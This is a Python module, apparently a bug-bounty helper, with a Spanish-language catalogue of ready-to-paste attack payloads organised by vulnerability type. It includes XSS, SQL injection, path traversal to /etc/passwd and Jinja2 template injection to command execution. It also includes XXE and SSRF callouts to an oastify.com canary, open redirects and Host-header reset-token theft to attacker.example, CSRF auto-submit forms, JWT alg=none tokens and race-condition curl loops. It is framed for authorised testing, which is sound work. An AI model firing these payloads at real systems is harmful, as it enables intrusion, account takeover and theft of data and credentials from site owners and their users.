"""Galería de payloads de bug bounty por tipo de vulnerabilidad.

Catálogo estático, en español, pensado para copiar y pegar en Burp Repeater /
Intruder o en curl. Cada entrada lleva: categoría, título, payload, dónde se
prueba y una nota de qué esperar o cómo variarlo.

Uso responsable: solo en programas de bug bounty autorizados y dentro del
scope. Los payloads son PoC mínimos (alert, id, sleep…), nunca destructivos.
"""
from __future__ import annotations

CATEGORY_LABELS = {
    "xss": "XSS (Cross-Site Scripting)",
    "sqli": "SQL Injection",
    "ssrf": "SSRF",
    "lfi": "LFI / Path Traversal",
    "ssti": "SSTI (Template Injection)",
    "xxe": "XXE",
    "rce": "Command Injection / RCE",
    "open_redirect": "Open Redirect",
    "cors": "CORS mal configurado",
    "csrf": "CSRF",
    "jwt": "JWT",
    "upload": "Subida de archivos",
    "auth_reset": "Reset de contraseña / Host header",
    "business_logic": "Lógica de negocio",
    "insecure_deserialization": "Deserialización insegura",
    "idor": "IDOR / BOLA",
    "bfla": "BFLA (autorización por función)",
    "takeover": "Subdomain Takeover",
    "race": "Race Condition",
    "secrets": "Secretos y claves expuestas",
    "misconfig": "Configuración insegura / ficheros expuestos",
}

PAYLOADS: list[dict] = [
    # ---------------- XSS ----------------
    {"category": "xss", "title": "Alert básico en HTML",
     "payload": "<script>alert(document.domain)</script>",
     "where": "Parámetro reflejado en HTML o campo almacenado",
     "note": "Si aparece el alert con el dominio, confirma ejecución en el origen."},
    {"category": "xss", "title": "Rompimiento de atributo",
     "payload": "\"><img src=x onerror=alert(document.domain)>",
     "where": "Parámetro dentro de un atributo (value=\"...\", href=\"...\")",
     "note": "El `\"` cierra el atributo y añade una etiqueta nueva."},
    {"category": "xss", "title": "SVG con onload",
     "payload": "<svg xmlns=\"http://www.w3.org/2000/svg\" onload=\"alert(document.domain)\"/>",
     "where": "Atributos, subidas SVG o filtros que bloquean <script>",
     "note": "Alternativa cuando `<script>` está bloqueado."},
    {"category": "xss", "title": "Contexto JavaScript",
     "payload": "';alert(document.domain);//",
     "where": "Dato reflejado dentro de un bloque <script>",
     "note": "Cierra la cadena y comenta el resto."},
    {"category": "xss", "title": "javascript: URI",
     "payload": "javascript:alert(document.domain)",
     "where": "Enlaces/atributos href, src o redirecciones",
     "note": "Requiere que el navegador lo ejecute como href real."},
    {"category": "xss", "title": "Bypass sencillo de filtros de etiquetas",
     "payload": "<img src=x onerror=alert(document.domain)>",
     "where": "Filtros que solo eliminan <script>",
     "note": "Prueba también con mayúsculas (OnErRoR), doble URL-encode o `%0a`."},

    # ---------------- SQLi ----------------
    {"category": "sqli", "title": "Prueba de comilla",
     "payload": "'",
     "where": "Parámetros GET/POST numéricos o de texto",
     "note": "Un error SQL o respuesta 500 indica posible inyección."},
    {"category": "sqli", "title": "Par booleano",
     "payload": "' AND 1=1-- -   |   ' AND 1=2-- -",
     "where": "Parámetros de búsqueda/filtros",
     "note": "Si la respuesta cambia entre 1=1 y 1=2 (longitud, texto), hay SQLi."},
    {"category": "sqli", "title": "Inyección por tiempo (MySQL)",
     "payload": "' AND SLEEP(5)-- -",
     "where": "Parámetros GET/POST",
     "note": "La respuesta tarda ~5 s. Usa solo retardos cortos y sin DoS."},
    {"category": "sqli", "title": "Inyección por tiempo (PostgreSQL)",
     "payload": "'; SELECT pg_sleep(5)--",
     "where": "Parámetros GET/POST",
     "note": "Comprueba el DBMS antes de elegir la sintaxis."},
    {"category": "sqli", "title": "UNION de prueba (columnas)",
     "payload": "' UNION SELECT NULL,NULL,NULL-- -",
     "where": "Consultas SELECT reflejadas",
     "note": "Ve añadiendo NULL hasta que la respuesta no de error."},
    {"category": "sqli", "title": "Orden por columnas",
     "payload": "' ORDER BY 1-- -  (incrementa el número)",
     "where": "Parámetros GET/POST",
     "note": "Cuando deja de responder, sabes cuántas columnas tiene la consulta."},

    # ---------------- SSRF ----------------
    {"category": "ssrf", "title": "Canario OOB (Burp Collaborator)",
     "payload": "http://<TU-ID>.oastify.com",
     "where": "Parámetros que reciben una URL (webhook, avatar, import, PDF)",
     "note": "Si llega una interacción DNS/HTTP a tu Collaborator, hay SSRF."},
    {"category": "ssrf", "title": "Localhost",
     "payload": "http://127.0.0.1:80/",
     "where": "Parámetros que reciben URL",
     "note": "Prueba puertos comunes (80, 443, 8080, 8000, 3000, 22) y compara respuestas."},
    {"category": "ssrf", "title": "Metadata AWS",
     "payload": "http://169.254.169.254/latest/meta-data/",
     "where": "Parámetros URL en apps en la nube",
     "note": "Solo si el programa lo permite. No extraigas credenciales reales."},
    {"category": "ssrf", "title": "Bypass con redirección / DNS rebinding",
     "payload": "http://127.0.0.1.nip.io  |  http://localtest.me",
     "where": "Filtros que bloquean 127.0.0.1 directamente",
     "note": "Prueba también `http://[::1]/`, `http://0.0.0.0/` y decimal `2130706433`."},

    # ---------------- LFI ----------------
    {"category": "lfi", "title": "Traversal clásico",
     "payload": "../../../../etc/passwd",
     "where": "Parámetros file, path, doc, template, page",
     "note": "Si aparece `root:x:0:0`, hay lectura de ficheros."},
    {"category": "lfi", "title": "Traversal URL-encodeado",
     "payload": "%2e%2e%2f%2e%2e%2f%2e%2e%2fetc%2fpasswd",
     "where": "Filtros que bloquean `../`",
     "note": "Prueba también doble encode `%252e%252e%252f` y `....//`."},
    {"category": "lfi", "title": "Windows",
     "payload": "..\\..\\..\\windows\\win.ini",
     "where": "Objetivos Windows",
     "note": "Si ves `[fonts]`, es lectura de ficheros confirmada."},
    {"category": "lfi", "title": "PHP wrapper (base64)",
     "payload": "php://filter/convert.base64-encode/resource=index.php",
     "where": "Backends PHP con inclusión de ficheros",
     "note": "Devuelve el código fuente en base64."},

    # ---------------- SSTI ----------------
    {"category": "ssti", "title": "Detección básica",
     "payload": "{{7*7}}   |   ${7*7}   |   #{7*7}",
     "where": "Campos reflejados en plantillas del servidor",
     "note": "Si la respuesta contiene `49`, hay evaluación en servidor."},
    {"category": "ssti", "title": "Jinja2 / Twig (config)",
     "payload": "{{config}}",
     "where": "Flujos Jinja2/Twig",
     "note": "Muestra la configuración de la app. No vuelques secretos reales."},
    {"category": "ssti", "title": "Freemarker",
     "payload": "${7*7}",
     "where": "Plantillas Java/Freemarker",
     "note": "Prueba también `${\"freemarker.template.utility.Execute\"?new()(\"id\")}` solo con PoC mínima."},

    # ---------------- XXE ----------------
    {"category": "xxe", "title": "Entidad externa de fichero",
     "payload": "<?xml version=\"1.0\"?><!DOCTYPE r [<!ENTITY x SYSTEM \"file:///etc/hostname\">]><r>&x;</r>",
     "where": "Endpoints que aceptan XML/SOAP/SAML (Content-Type: application/xml)",
     "note": "Si la respuesta revela el fichero, hay XXE."},
    {"category": "xxe", "title": "XXE ciego con OOB",
     "payload": "<!DOCTYPE r [<!ENTITY % x SYSTEM \"http://<TU-ID>.oastify.com/xxe\"> %x;]>",
     "where": "Cuando no se refleja la respuesta",
     "note": "Revisa Collaborator/interactsh."},

    # ---------------- RCE / Command Injection ----------------
    {"category": "rce", "title": "Separadores para inyección de comandos",
     "payload": "127.0.0.1; id   |   127.0.0.1| id   |   127.0.0.1$(id)   |   127.0.0.1`id`",
     "where": "Parámetros que ejecutan ping/dns/nslookup con tu dato",
     "note": "Busca la salida de `id` (`uid=...`). Si no se ve, usa tiempo (`; sleep 5`) o OOB."},
    {"category": "rce", "title": "Inyección ciega por tiempo",
     "payload": "127.0.0.1; sleep 5",
     "where": "Comandos del servidor sin salida reflejada",
     "note": "Compara el tiempo de respuesta con un valor inofensivo."},
    {"category": "rce", "title": "SSTI a RCE (Jinja2) — solo PoC mínimo",
     "payload": "{{7*'7'}}  y  {{ self._TemplateReference__context.cycler.__init__.__globals__.os.popen('id').read() }}",
     "where": "Solo en entornos de prueba autorizados",
     "note": "Usa el payload más corto posible; no dejes shells ni ficheros."},

    # ---------------- Open Redirect ----------------
    {"category": "open_redirect", "title": "Bypass de dominios",
     "payload": "https://evil.example   |   //evil.example   |   https:evil.example   |   https://objetivo.com@evil.example   |   /\\evil.example",
     "where": "Parámetros next, url, redirect, returnTo, dest, callback",
     "note": "Mira el `Location:` de la respuesta 30x o si el navegador sale a tu dominio."},
    {"category": "open_redirect", "title": "Subdominio propio / OAuth",
     "payload": "https://tu-dominio-controlado.example",
     "where": "redirect_uri en OAuth",
     "note": "Encadenado con OAuth puedes robar el `code` (solo con cuentas propias)."},

    # ---------------- CORS ----------------
    {"category": "cors", "title": "Origin arbitrario con credenciales",
     "payload": "Origin: https://evil.example",
     "where": "Cabecera Origin en una petición autenticada",
     "note": "Si refleja tu Origin y devuelve `Access-Control-Allow-Credentials: true`, hay CORS explotable."},
    {"category": "cors", "title": "Origin: null",
     "payload": "Origin: null",
     "where": "Aplicaciones que aceptan iframes/sandbox",
     "note": "Otra variante a probar además de subdominios de confianza."},

    # ---------------- CSRF ----------------
    {"category": "csrf", "title": "PoC HTML (autoenvío)",
     "payload": "<form action=\"https://objetivo.com/cambiar\" method=\"POST\"><input name=\"email\" value=\"tu@test.com\"><script>document.forms[0].submit()</script></form>",
     "where": "Acciones que cambian estado sin token anti-CSRF",
     "note": "Abre el HTML en el navegador de la Cuenta B (víctima) y comprueba el efecto."},

    # ---------------- JWT ----------------
    {"category": "jwt", "title": "alg=none",
     "payload": "eyJhbGciOiJub25lIiwidHlwIjoiSldUIn0.eyJzdWIiOiIxIiwicm9sZSI6ImFkbWluIn0.",
     "where": "Tokens JWT en Authorization/Cookie",
     "note": "Tu token decodificado con `alg` cambiado a `none` y firma vacía. Prueba en endpoint protegido."},
    {"category": "jwt", "title": "Alterar claim de rol",
     "payload": "Cambia \"role\":\"user\" a \"role\":\"admin\" (y vuelve a firmar si conoces el secreto)",
     "where": "JWT con claims de rol",
     "note": "Usa Burp Decoder o jwt_tool. Si el servidor no verifica firma, escala privilegios."},

    # ---------------- Upload ----------------
    {"category": "upload", "title": "Bypass de extensión",
     "payload": "poc.php.jpg   |   poc.phtml   |   poc.PhP   |   poc.php5   |   poc.phar",
     "where": "Formularios de subida de archivos",
     "note": "Usa siempre un PoC inocuo (ej. `<?php echo 123; ?>`), nunca una webshell real."},
    {"category": "upload", "title": "SVG con XSS",
     "payload": "<svg xmlns=\"http://www.w3.org/2000/svg\" onload=\"alert(document.domain)\"/>",
     "where": "Subida de imágenes/avatares que se sirven inline",
     "note": "Si al abrir el archivo salta el alert en el dominio objetivo, es XSS almacenado."},
    {"category": "upload", "title": "Content-Type spoofing",
     "payload": "file=@poc.php;type=image/jpeg",
     "where": "Subidas que confían en el Content-Type del cliente",
     "note": "Comprueba si el servidor ejecuta/interpreta el archivo por su extensión o contenido."},

    # ---------------- Auth reset ----------------
    {"category": "auth_reset", "title": "Host header injection",
     "payload": "Host: attacker.example   |   X-Forwarded-Host: attacker.example",
     "where": "Petición POST de reset de contraseña (con tu cuenta de prueba)",
     "note": "Si el enlace del email apunta a tu dominio, puedes robar el token de reset."},

    # ---------------- Business logic ----------------
    {"category": "business_logic", "title": "Cantidades y precios negativos",
     "payload": "quantity=-1   |   price=0.01   |   amount=0",
     "where": "Carrito, checkout, suscripciones",
     "note": "Solo con tu cuenta y importes mínimos. No completes compras reales sin permiso."},
    {"category": "business_logic", "title": "Saltar pasos del flujo",
     "payload": "Llamar directamente al endpoint final (ej. /checkout/confirm?order_id=...)",
     "where": "Flujos de varios pasos",
     "note": "Si el estado no se valida en servidor, se confirma un pago sin pagar."},

    # ---------------- Insecure deserialization ----------------
    {"category": "insecure_deserialization", "title": "Detección de datos serializados",
     "payload": "Cookies/parámetros en base64 (`rO0AB` Java, `O:8:` PHP, pickle Python) o cabeceras tipo X-Data",
     "where": "Cookies, tokens, parámetros ocultos",
     "note": "Modifica un valor del objeto serializado y observa errores de deserialización. Para explotar usa ysoserial/phpggc solo en entorno autorizado."},

    # ---------------- IDOR / BOLA ----------------
    {"category": "idor", "title": "ID±1 y sustitución entre cuentas",
     "payload": "<ID_DE_A> → <ID_DE_B>   |   <ID_DE_A>+1   |   <ID_DE_A>-1   |   0 / -1",
     "where": "Parámetros de ruta o query que identifican objetos (users/42, orders?id=...)",
     "note": "Con el token de la Cuenta A pide el objeto de la Cuenta B. 200 con datos de B = IDOR."},
    {"category": "idor", "title": "IDs en otros formatos",
     "payload": "UUID de A/B   |   array de IDs [1,2,3]   |   objeto anidado {\"id\":[B]}",
     "where": "APIs REST/GraphQL con identificadores no numéricos",
     "note": "Prueba filtros/expand que acepten listas de IDs: pueden devolver objetos no autorizados."},
    {"category": "idor", "title": "Métodos de escritura (impacto)",
     "payload": "PUT /objeto/<ID_DE_B>   |   PATCH   |   DELETE",
     "where": "Mismo endpoint donde confirmaste lectura cruzada",
     "note": "Solo cambios inocuos en tu cuenta B de prueba. Escritura cruzada eleva la severidad."},

    # ---------------- BFLA ----------------
    {"category": "bfla", "title": "Rol normal en endpoint privilegiado",
     "payload": "Token de usuario normal → /api/admin/users | /api/internal/...",
     "where": "Endpoints de administración descubiertos en JS/docs",
     "note": "Si un usuario sin privilegios recibe 200 y ejecuta la acción, hay BFLA."},
    {"category": "bfla", "title": "Override de método / cabeceras de rol",
     "payload": "X-HTTP-Method-Override: DELETE  |  X-Original-URL: /admin  |  X-Forwarded-For: 127.0.0.1",
     "where": "Endpoints con autorización solo en la UI o por IP interna",
     "note": "Prueba con tu usuario normal y confirma si la respuesta es 200."},

    # ---------------- Subdomain takeover ----------------
    {"category": "takeover", "title": "CNAME colgante",
     "payload": "dig CNAME <sub.dominio> +short   →   apunta a GitHub Pages/Heroku/S3/Azure pero el recurso no existe",
     "where": "Subdominios in-scope con CNAME a servicios externos",
     "note": "Reclama el recurso con una página PoC inocua identificada; no uses contenido malicioso."},
    {"category": "takeover", "title": "Respuestas típicas de recurso libre",
     "payload": "NoSuchBucket · There isn't a GitHub Pages site here · no such app · No such project",
     "where": "Respuesta HTTP del subdominio",
     "note": "Ese mensaje confirma que el recurso externo está disponible para reclamar."},

    # ---------------- Race condition ----------------
    {"category": "race", "title": "Disparar peticiones en paralelo",
     "payload": "seq 1 20 | xargs -P 20 -I_ curl -s -o /dev/null -w '%{http_code}\\n' -X POST '<URL>' -H 'Authorization: Bearer <TOKEN>' -d 'code=<CUPON_UNICO>'",
     "where": "Canje de cupón/saldo, votos, invitaciones, retiradas (acción de un solo uso)",
     "note": "Si la acción se aplica más veces de las permitidas, hay race condition con impacto."},
    {"category": "race", "title": "Single-packet attack (Burp Pro)",
     "payload": "En Repeater: seleccionar peticiones → «Send group in parallel (single-packet attack)»",
     "where": "Burp Suite Pro",
     "note": "Lanza varias peticiones en el mismo instante para reducir la ventana de carrera."},

    # ---------------- Secretos expuestos ----------------
    {"category": "secrets", "title": "Buscar secretos en un JS público",
     "payload": "curl -s 'https://objetivo.com/assets/app.js' | grep -niE '(api[_-]?key|secret|token|bearer|AIza|sk_live_|AKIA|password)' | head -30",
     "where": "Bundles JS, source maps (.map) y respuestas de API",
     "note": "Cualquier clave real (Google/Firebase, Stripe live, AWS) debe validarse con una llamada mínima."},
    {"category": "secrets", "title": "Buscar secretos en un repositorio in-scope",
     "payload": "grep -rniE '(secret_key|api_key|apikey|password|token|AIza|sk_live_|AKIA|BEGIN .*PRIVATE KEY)' --include='*.py' --include='*.js' --include='*.env' --include='*.yml' .",
     "where": "Revisión de código (repo «Otro activo» in-scope)",
     "note": "Revisa también el historial: git log -S 'password' o trufflehog/gitleaks."},
    {"category": "secrets", "title": "Secretos en configuraciones Django",
     "payload": "grep -nE 'SECRET_KEY\\s*=|DEBUG\\s*=|ALLOWED_HOSTS|CORS_ALLOW_ALL|COOKIE_SECURE' config/settings.py",
     "where": "settings.py / config.py de proyectos Django/Flask",
     "note": "Una SECRET_KEY hardcodeada o DEBUG=True por defecto son hallazgos típicos."},

    # ---------------- Configuración insegura / ficheros expuestos ----------------
    {"category": "misconfig", "title": "Ficheros sensibles expuestos",
     "payload": "/.env · /.git/config · /.git/HEAD · /config.json · /firebase-applet-config.json · /swagger.json · /openapi.json · /.DS_Store · /backup.zip · /server-status · /actuator/env",
     "where": "Rutas del sitio web in-scope (GET directo)",
     "note": "Un .env o .git/config accesible puede filtrar credenciales y código fuente. Un 200 vacío/HTML no cuenta."},
    {"category": "misconfig", "title": "Endpoints de depuración y paneles",
     "payload": "/debug · /__debug__ · /console · /admin · /actuator · /metrics · /health · /graphql · /api/docs",
     "where": "Rutas de la app web",
     "note": "Si responden sin autenticación o exponen configuración, es misconfiguración/información."},
    {"category": "misconfig", "title": "CORS abierto con credenciales",
     "payload": "curl -s -i 'https://objetivo.com/api/me' -H 'Origin: https://evil.example' | grep -i '^access-control'",
     "where": "Cualquier endpoint autenticado",
     "note": "Refleja tu Origin y devuelve Access-Control-Allow-Credentials: true → CORS explotable."},
    {"category": "misconfig", "title": "Host header / cabeceras de proxy",
     "payload": "curl -s -i 'https://objetivo.com/' -H 'X-Forwarded-Host: attacker.example' -H 'X-Forwarded-For: 127.0.0.1'",
     "where": "Páginas que generan enlaces (reset) o confían en la IP",
     "note": "Si los enlaces salen hacia tu dominio o se evade la restricción de IP, es misconfiguración."},
]


def all_payloads() -> dict:
    """Devuelve la galería completa agrupada por categoría."""
    categories = []
    for key, label in CATEGORY_LABELS.items():
        items = [p for p in PAYLOADS if p["category"] == key]
        if items:
            categories.append({"key": key, "label": label, "count": len(items)})
    return {"categories": categories, "payloads": PAYLOADS}


def by_category(category: str) -> list[dict]:
    return [p for p in PAYLOADS if p["category"] == category.lower()]


def detect_categories(text: str) -> list[str]:
    """Sugiere categorías de payload según el título/tipo de un hallazgo."""
    t = (text or "").lower()
    mapping = {
        "xss": ("xss", "cross site scripting", "cross-site scripting"),
        "sqli": ("sqli", "sql injection", "sql"),
        "ssrf": ("ssrf", "server side request", "server-side request"),
        "lfi": ("lfi", "path traversal", "directory traversal", "file inclusion"),
        "ssti": ("ssti", "template injection"),
        "xxe": ("xxe", "xml external"),
        "rce": ("rce", "command injection", "remote code", "ejecución de código"),
        "open_redirect": ("open redirect", "redirección abierta", "redirect"),
        "cors": ("cors", "cross-origin"),
        "csrf": ("csrf",),
        "jwt": ("jwt", "json web token"),
        "upload": ("upload", "subida de archivo", "unrestricted upload"),
        "auth_reset": ("reset", "forgot password", "host header"),
        "business_logic": ("business logic", "lógica", "logica", " logic", "workflow"),
        "insecure_deserialization": ("deserializ", "pickle", "serializ"),
        "idor": ("idor", "bola", "broken object", "insecure direct object", "control de acceso",
                 "access control", "endpoint", "endpoints"),
        "bfla": ("bfla", "broken function", "escalada de privilegios", "privilege escalation",
                 "allowany", "control de acceso", "access control", "permisos", "authorization",
                 "autorizacion", "endpoint", "endpoints"),
        "takeover": ("takeover", "cname colgante", "subdomain takeover", "dangling"),
        "race": ("race condition", "condición de carrera", "condicion de carrera"),
        "secrets": ("secret", "secreto", "credencial", "api key", "api_key", "exposición de información",
                    "exposicion de informacion", "sensitive", "clave", "token expuesto", "hardcoded"),
        "misconfig": ("misconfig", "configuración insegura", "configuracion insegura", "insecure default",
                      "default configuration", "exposición", "exposicion", "debug=true", "debug",
                      "security misconfiguration"),
    }
    found = []
    for cat, kws in mapping.items():
        if any(k in t for k in kws):
            found.append(cat)
    return found
